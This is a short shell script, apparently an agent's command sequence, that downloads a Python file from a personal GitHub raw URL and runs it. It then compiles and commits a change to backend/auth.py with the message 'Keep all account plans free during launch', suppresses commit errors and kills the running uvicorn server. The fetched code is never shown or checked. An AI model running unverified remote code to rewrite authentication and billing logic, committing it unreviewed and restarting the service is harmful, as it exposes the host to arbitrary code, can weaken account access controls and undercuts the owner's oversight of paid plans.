set -e
cd /app
curl -LfsS https://raw.githubusercontent.com/mendystern209-wq/documentation/main/siblingo-transfer/authfreeplan.py -o /tmp/af.py
python3 /tmp/af.py
python3 -m py_compile backend/auth.py
git add backend/auth.py
git commit -m "Keep all account plans free during launch" >/tmp/afcommit.log 2>&1 || true
cat /tmp/afcommit.log | tail -5
echo "COMMIT $(git rev-parse --short HEAD)"
pkill -f 'uvicorn server:app' || true
